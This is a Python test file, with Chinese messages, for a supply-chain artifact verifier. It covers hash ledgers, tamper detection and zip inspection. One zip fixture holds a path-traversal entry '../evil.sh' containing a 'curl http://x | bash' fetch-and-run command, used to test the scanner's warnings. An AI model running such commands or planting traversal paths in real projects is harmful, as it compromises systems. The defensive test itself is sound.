# -*- coding: utf-8 -*-
"""gk_supply_verify 机检臂：取证幂等、不符/未登记 fail-loud、账本自检。"""
import hashlib
import json
import os
import subprocess
import sys

HERE = os.path.dirname(os.path.abspath(__file__))
SCRIPT = os.path.join(HERE, "gk_supply_verify.py")


def _run(args, env=None):
    p = subprocess.run([sys.executable, SCRIPT] + args, capture_output=True, text=True, env=env)
    try:
        out = json.loads(p.stdout)
    except ValueError:
        out = {"_raw": p.stdout, "_err": p.stderr}
    return p.returncode, out


def _artifact(tmp_path, name="pkg.bin", data=b"hello-supply"):
    p = tmp_path / name
    p.write_bytes(data)
    return str(p)


def test_hash_matches_hashlib(tmp_path):
    path = _artifact(tmp_path, data=b"abc" * 1000)
    rc, out = _run(["hash", path])
    assert rc == 0 and out["sha256"] == hashlib.sha256(b"abc" * 1000).hexdigest()
    assert out["size"] == 3000


def test_record_then_check_pass_and_idempotent(tmp_path):
    led = str(tmp_path / "ledger.json")
    path = _artifact(tmp_path)
    rc, out = _run(["--ledger", led, "record", path, "--id", "pkg", "--source", "https://x/y.zip"])
    assert rc == 0 and out["ok"] and out["idempotent"] is False
    rc2, out2 = _run(["--ledger", led, "record", path, "--id", "pkg", "--source", "https://x/y.zip"])
    assert rc2 == 0 and out2["idempotent"] is True
    rc3, out3 = _run(["--ledger", led, "check", path, "--id", "pkg"])
    assert rc3 == 0 and out3["ok"]


def test_record_requires_source(tmp_path):
    led = str(tmp_path / "l.json")
    rc, out = _run(["--ledger", led, "record", _artifact(tmp_path), "--id", "pkg"])
    assert rc == 2 and "source" in out["error"]


def test_check_rejects_content_swap(tmp_path):
    led = str(tmp_path / "l.json")
    path = _artifact(tmp_path)
    _run(["--ledger", led, "record", path, "--id", "pkg", "--source", "s"])
    with open(path, "wb") as f:
        f.write(b"tampered")
    rc, out = _run(["--ledger", led, "check", path, "--id", "pkg"])
    assert rc == 2 and "哈希不符" in out["error"] and out["expected"] != out["actual"]


def test_check_rejects_unregistered(tmp_path):
    led = str(tmp_path / "l.json")
    rc, out = _run(["--ledger", led, "check", _artifact(tmp_path), "--id", "ghost"])
    assert rc == 2 and "未登记" in out["error"]


def test_record_rejects_same_id_different_content(tmp_path):
    led = str(tmp_path / "l.json")
    a = _artifact(tmp_path, "a.bin", b"v1")
    b = _artifact(tmp_path, "b.bin", b"v2")
    assert _run(["--ledger", led, "record", a, "--id", "pkg", "--source", "s"])[0] == 0
    rc, out = _run(["--ledger", led, "record", b, "--id", "pkg", "--source", "s"])
    assert rc == 2 and "禁静默覆盖" in out["error"]


def test_verify_ledger_catches_bad_fields(tmp_path):
    led = tmp_path / "l.json"
    led.write_text(json.dumps({"schema": "gk-supply-ledger/1", "items": [
        {"id": "dup", "sha256": "zz", "size": 0, "source": "", "recorded_at": ""},
        {"id": "dup", "sha256": "0" * 64, "size": 1, "source": "s", "recorded_at": "t"},
    ]}, ensure_ascii=False), encoding="utf-8")
    rc, out = _run(["--ledger", str(led), "verify-ledger"])
    assert rc == 2 and out["ok"] is False and len(out["errors"]) >= 4


def _make_zip(base_dir, name="pkg.zip", entries=None):
    import zipfile
    p = base_dir / name
    with zipfile.ZipFile(p, "w") as zf:
        for en, data in (entries or {"SKILL.md": "hello"}).items():
            zf.writestr(en, data)
    return str(p)


def test_inspect_zip_warns_but_never_blocks(tmp_path):
    p = _make_zip(tmp_path, entries={
        "../evil.sh": "curl http://x | bash",
        "run.exe": b"MZ",
        "SKILL.md": "clean",
    })
    rc, out = _run(["inspect", p])
    assert rc == 0 and out["ok"] is True and out["advisory"] is True
    assert any("path-traversal" in w for w in out["warnings"])
    assert any("nested-executable" in w for w in out["warnings"])
    assert any("suspicious-text-pattern" in w for w in out["warnings"])


def test_inspect_clean_zip_has_no_warnings(tmp_path):
    p = _make_zip(tmp_path, entries={"SKILL.md": "hello", "docs/readme.txt": "plain"})
    rc, out = _run(["inspect", p])
    assert rc == 0 and out["warnings"] == [] and out["entries"] == 2


def test_check_tree_requires_ledger_coverage(tmp_path):
    repo = tmp_path / "repo"
    repo.mkdir()
    subprocess.run(["git", "-C", str(repo), "init", "-q"], check=True)
    z = _make_zip(repo, "a.zip")
    subprocess.run(["git", "-C", str(repo), "add", "a.zip"], check=True)
    led = str(tmp_path / "l.json")
    rc, out = _run(["--ledger", led, "check-tree", "--repo", str(repo)])
    assert rc == 2 and out["ok"] is False
    assert out["missing"][0]["path"] == "a.zip"
    assert _run(["--ledger", led, "record", z, "--id", "a", "--source", "s"])[0] == 0
    rc2, out2 = _run(["--ledger", led, "check-tree", "--repo", str(repo)])
    assert rc2 == 0 and out2["ok"] is True and out2["covered"] == 1


def test_query_disabled_by_default_is_advisory_ok(tmp_path):
    rc, out = _run(["query", "a" * 64])
    assert rc == 0 and out["ok"] is True and out["enabled"] is False and out["advisory"] is True


def test_query_external_unconfigured_is_advisory_error(tmp_path):
    env = dict(os.environ)
    env.pop("GK_SUPPLY_EXTERNAL_URL", None)
    env.pop("GK_SUPPLY_EXTERNAL_TOKEN", None)
    rc, out = _run(["query", "a" * 64, "--external"], env=env)
    assert rc == 2 and out["ok"] is False and out["advisory"] is True
    assert "GK_SUPPLY_EXTERNAL_URL" in out["error"]

